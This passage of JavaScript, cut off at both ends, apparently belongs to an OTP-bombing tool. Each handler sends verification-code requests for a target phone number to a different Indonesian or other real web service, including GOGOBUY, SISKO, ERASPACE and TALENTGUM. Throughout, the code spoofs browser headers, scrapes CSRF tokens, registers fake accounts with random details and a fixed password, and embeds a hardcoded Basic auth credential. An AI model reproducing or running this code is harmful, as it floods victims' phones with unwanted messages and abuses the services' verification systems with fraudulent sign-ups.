                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            action: 'send_otp',
                            phone: raw
                        }).toString()
                    });
                }, (data) => data?.success === true && data?.data?.success === true)
            },

            // GOGOBUY
            {
                name: 'GOGOBUY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    return fetchApi('https://admin.gogobuy.id/api/wanlshop/user/whatsapp_sendcode', {
                        method: 'POST',
                        headers: {
                            'authority': 'admin.gogobuy.id',
                            'accept': 'text/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json;charset=UTF-8',
                            'lang': 'indonesia',
                            'origin': 'https://mp.gogobuy.id',
                            'referer': 'https://mp.gogobuy.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            mobile: raw,
                            quhao: '62'
                        })
                    });
                }, (data) => data?.code === 1 && String(data?.msg || '').toLowerCase().includes('successful'))
            },

            // SUPERINTENSIF
            {
                name: 'SUPERINTENSIF',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;

                    const randomName = ['Budi', 'Andi', 'Caca', 'Dedi', 'Eka', 'Fani', 'Gilang', 'Hana'][Math.floor(Math.random() * 8)];
                    const randomStr = Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${Date.now()}${randomStr}@gmail.com`;
                    const randomPass = Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const password = `Pass${randomPass}@123`;
                    const referralCode = ['SUPER123', 'INTENSIF', 'BELAJAR', 'JADI', 'MUDAH'][Math.floor(Math.random() * 5)];


                    try {
                        await fetchApi('https://api.superintensif.com/users', {
                            method: 'POST',
                            headers: {
                                'accept': '*/*',
                                'accept-language': getRandomAcceptLanguage(),
                                'content-type': 'application/json',
                                'origin': 'https://app.superintensif.com',
                                'referer': 'https://app.superintensif.com/',
                                'user-agent': profile.userAgent
                            },
                            body: JSON.stringify({
                                name: randomName,
                                email: randomEmail,
                                whatsapp: raw,
                                password: password,
                                referralCode: referralCode
                            })
                        });
                    } catch (e) {
                    }

                    return fetchApi('https://api.superintensif.com/user-auth/password-reset/request', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://app.superintensif.com',
                            'referer': 'https://app.superintensif.com/',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            whatsapp: raw
                        })
                    });
                }, (data) => {
                    const msg = data?.message || '';
                    if (msg.includes('Kode OTP berhasil terkirim')) return true;
                    if (msg) return true;
                    return false;
                })
            },

            // SISKO
            {
                name: 'SISKO',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomStr = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const nama = `User ${randomStr.charAt(0).toUpperCase()}${randomStr.substring(1)}`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://register.sisko-online.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const namaEncoded = nama.replace(/ /g, '+');

                    return fetchApi('https://register.sisko-online.com/otp_request.php', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://register.sisko-online.com',
                            'referer': 'https://register.sisko-online.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            hp: raw,
                            nama: namaEncoded
                        }).toString()
                    });
                }, (data) => data?.success === true)
            },

            // DWIDAYATOUR
            {
                name: 'DWIDAYATOUR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw.substring(2);

                    const formattedPhone = '+62 ' + raw;
                    const randomStr = Array.from({length: 12}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const email = `user${randomStr}@gmail.com`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://www.dwidayatour.co.id/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const tokenMatch = html.match(/<input[^>]*name="__RequestVerificationToken"[^>]*value="([^"]+)"/);
                    if (!tokenMatch) return getResp;

                    return fetchApi('https://www.dwidayatour.co.id/General/VerificationOtp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.dwidayatour.co.id',
                            'referer': 'https://www.dwidayatour.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            username: email,
                            mobile: formattedPhone,
                            isResendOTP: 'true',
                            resendOTPType: 'MOBILE'
                        }).toString()
                    });
                }, (data, response) => response?.status === 200)
            },

            // PRESTIGETALENT
            {
                name: 'PRESTIGETALENT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomStr = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const name = `Test ${randomStr.charAt(0).toUpperCase()}${randomStr.substring(1)}`;
                    const email = `test${randomStr}@gmail.com`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://prestigetalent.id/?r=daftar', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf"[^>]*content="([^"]+)"/);
                    if (!csrfMatch) return getResp;

                    return fetchApi('https://prestigetalent.id/?r=api/reg/start', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://prestigetalent.id',
                            'referer': 'https://prestigetalent.id/?r=daftar',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf': csrfMatch[1],
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            name: name,
                            email: email,
                            wa: raw,
                            ch: 'wa',
                            ref: '',
                            csrf: csrfMatch[1]
                        }).toString()
                    });
                }, (data) => data?.ok === true)
            },

            // TAALENTA
            {
                name: 'TAALENTA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw;
                    else raw = '0' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://taalenta.id/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (!csrfMatch) return getResp;

                    return fetchApi('https://taalenta.id/masuk-wa/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://taalenta.id',
                            'referer': 'https://taalenta.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfMatch[1],
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({ phone: raw })
                    });
                }, (data) => data?.ok === true)
            },

            // ROYALPROGRESS
            {
                name: 'ROYALPROGRESS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://patient.royalprogress.com/id/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (!tokenMatch) return getResp;

                    return fetchApi('https://patient.royalprogress.com/id/login', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://patient.royalprogress.com',
                            'referer': 'https://patient.royalprogress.com/id/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: tokenMatch[1],
                            phone: raw
                        }).toString()
                    });
                }, (data, response) => response?.status === 200)
            },

            // BOGAKREASI
            {
                name: 'BOGAKREASI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+' + raw;
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;

                    return fetchApi('https://core.bogakreasi.id/api/users-permissions/sign-in', {
                        method: 'POST',
                        headers: {
                            'authority': 'core.bogakreasi.id',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.bogakreasi.id',
                            'referer': 'https://www.bogakreasi.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            identifier: raw,
                            email: null,
                            fullName: null,
                            outlet: null,
                            refCode: null,
                            isRememberSessionValid: false
                        })
                    });
                }, (data) => data?.message === 'otpSent')
            },

            // EVENTTITANS
            {
                name: 'EVENTTITANS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    return fetchApi('https://tsecure.eventtitans.com/api/account/CompanyRegistration', {
                        method: 'POST',
                        headers: {
                            'authority': 'tsecure.eventtitans.com',
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://admin.eventtitans.com',
                            'referer': 'https://admin.eventtitans.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: new URLSearchParams({
                            UserName: '',
                            LastName: '',
                            CompanyName: '',
                            currency_id: '1',
                            country_id: '1',
                            EmailId: '',
                            ContactNumber: raw,
                            Password: '',
                            FEIN: '',
                            Website: '',
                            IPAddress: '',
                            Location: '',
                            Browser: '',
                            Latitude: '',
                            Longitude: '',
                            CountryName: '',
                            isfromregistration: 'false',
                            PackageId: '100',
                            ReferralCode: '',
                            WebProjectId: '3',
                            CountryCodeName: 'id',
                            InSurvey: '0',
                            CountryId: '0'
                        }).toString()
                    });
                }, (data) => data?.StatusId === 1)
            },

            // ITKESMU
            {
                name: 'ITKESMU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const randomName = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 900 + 100)}@gmail.com`;
                    const password = 'Xvision666@';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://e-pmb.itkesmusidrap.ac.id/registrasi', {
                        headers: {
                            'authority': 'e-pmb.itkesmusidrap.ac.id',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://e-pmb.itkesmusidrap.ac.id/',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const postResp = await fetchApi('https://e-pmb.itkesmusidrap.ac.id/registrasi', {
                        method: 'POST',
                        headers: {
                            'authority': 'e-pmb.itkesmusidrap.ac.id',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://e-pmb.itkesmusidrap.ac.id',
                            'referer': 'https://e-pmb.itkesmusidrap.ac.id/registrasi',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            nama_lengkap: randomName,
                            kode_negara: '+62',
                            nomor_ponsel: raw,
                            email: randomEmail,
                            password: password,
                            konfirmasi_password: password,
                            register: ''
                        }).toString()
                    });

                    const html = await postResp.text();
                    if (html.includes('alert-success') || html.includes('otpForm') || html.includes('OTP')) return postResp;

                    return postResp;
                }, (data, response) => response?.status === 200)
            },

            // SHARESCART
            {
                name: 'SHARESCART',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const name = Array.from({length: Math.floor(Math.random() * 6) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const password = Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const pageUrl = 'https://www.sharescart.com/unlisted-shares/company/royal-care-super-speciality-hospital-limited/';

                    const getResp = await fetchApi(pageUrl, {
                        headers: {
                            'authority': 'www.sharescart.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = null;
                    const inputMatch = html.match(/name="CSRF_Token"\s+value="([^"]+)"/);
                    if (inputMatch) csrfToken = inputMatch[1];
                    if (!csrfToken) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) csrfToken = metaMatch[1];
                    }
                    if (!csrfToken) {
                        const regexMatch = html.match(/CSRF_Token"\s+value="([^"]+)"/);
                        if (regexMatch) csrfToken = regexMatch[1];
                    }
                    if (!csrfToken) return getResp;

                    return fetchApi('https://www.sharescart.com/form_submit.php', {
                        method: 'POST',
                        headers: {
                            'authority': 'www.sharescart.com',
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.sharescart.com',
                            'referer': pageUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            form1_Name: name,
                            form1_country_code: '62',
                            form1_phone: raw,
                            form1_Email: '',
                            form1_otp: '',
                            form1_pwd: password,
                            CSRF_Token: csrfToken,
                            formname: 'user_signup_send_otp'
                        }).toString()
                    });
                }, (data) => data?.status === 'Success' && data?.code === '1')
            },

            // TALENTGUM
            {
                name: 'TALENTGUM',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://talentgum.com/campaign/register', {
                        headers: {
                            'authority': 'talentgum.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'cross-site',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const xsrfMatch = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
                    if (!xsrfMatch) return getResp;

                    const xsrfToken = decodeURIComponent(xsrfMatch[1]);
                    const engagementId = Math.floor(Math.random() * 15) + 1;

                    return fetchApi('https://talentgum.com/ng-api/v1/sendOTPForLoginORSignup', {
                        method: 'POST',
                        headers: {
                            'authority': 'talentgum.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json;charset=UTF-8',
                            'origin': 'https://talentgum.com',
                            'referer': 'https://talentgum.com/campaign/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-xsrf-token': xsrfToken,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            timezone: 'Asia/Jakarta',
                            country_code: '+62',
                            cust_id: raw,
                            engagement_id: engagementId,
                            action_type: 'campaign',
                            action: null
                        })
                    });
                }, (data) => data?.login === true || data?.action_type === 'signup')
            },

            // ERASPACE
            {
                name: 'ERASPACE',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const firstname = Array.from({length: Math.floor(Math.random() * 6) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const lastname = Array.from({length: Math.floor(Math.random() * 5) + 3}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const email = `${Array.from({length: 12}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}@gmail.com`;
                    const birthdate = `${Math.floor(Math.random() * 36) + 1970}-${String(Math.floor(Math.random() * 12) + 1).padStart(2, '0')}-${String(Math.floor(Math.random() * 28) + 1).padStart(2, '0')}`;
                    const gender = Math.random() > 0.5 ? 'male' : 'female';
                    const password = 'Xvision666@';
                    const deviceId = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });

                    const signature = require('crypto').createHash('sha256').update(`erafone${deviceId}${raw}`).digest('hex');

                    const BASIC_AUTH = 'Y3VzdGJhc2ljOk9MV2llWlVvQlA=';

                    try {
                        await fetchApi('https://jeanne.eraspace.com/customers/v2.1/auth/register', {
                            method: 'POST',
                            headers: {
                                'authority': 'jeanne.eraspace.com',
                                'accept': 'application/json, text/plain, */*',
                                'accept-language': getRandomAcceptLanguage(),
                                'authorization': `Basic ${BASIC_AUTH}`,
                                'content-type': 'application/json',
                                'device-id': deviceId,
                                'origin': 'https://erafone.com',
                                'platform': 'erafone-web',
                                'referer': 'https://erafone.com/',
                                'sec-ch-ua': profile.secChUa,
                                'sec-ch-ua-mobile': profile.secChUaMobile,
                                'sec-ch-ua-platform': profile.secChUaPlatform,
                                'sec-fetch-dest': 'empty',
                                'sec-fetch-mode': 'cors',
                                'sec-fetch-site': 'cross-site',
                                'source': 'erafone',
                                'user-agent': profile.userAgent
                            },
                            body: JSON.stringify({
                                referralCode: '',
                                marketingTermAndCondition: true,
                                firstname: firstname,
                                lastname: lastname,
                                phonenumber: raw,
                                email: email,
                                dateOfBirth: birthdate,
                                password: password,
                                confirm_password: password,
                                termAndCondition: true,
                                gender: gender
                            })
                        });
                    } catch (e) {
                    }

                    return fetchApi('https://jeanne.eraspace.com/customers/v2.1/otp/request', {
                        method: 'POST',
                        headers: {
                            'authority': 'jeanne.eraspace.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': `Basic ${BASIC_AUTH}`,
                            'content-type': 'application/json',
                            'device-id': deviceId,
                            'origin': 'https://erafone.com',
                            'otp-client': 'erafone',
                            'otp-provider': 'whatsapp',
                            'platform': 'erafone-web',
                            'referer': 'https://erafone.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'cross-site',
                            'signature': signature,
                            'sms-client': 'erafone',
                            'source': 'erafone',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            identifier: raw,
                            type: 'identifier_validation'
                        })
                    });
                }, (data) => data?.message === 'Success Request OTP')
            },

            // MERRIES
            {
                name: 'MERRIES',
                handler: createApiHandler(async () => {
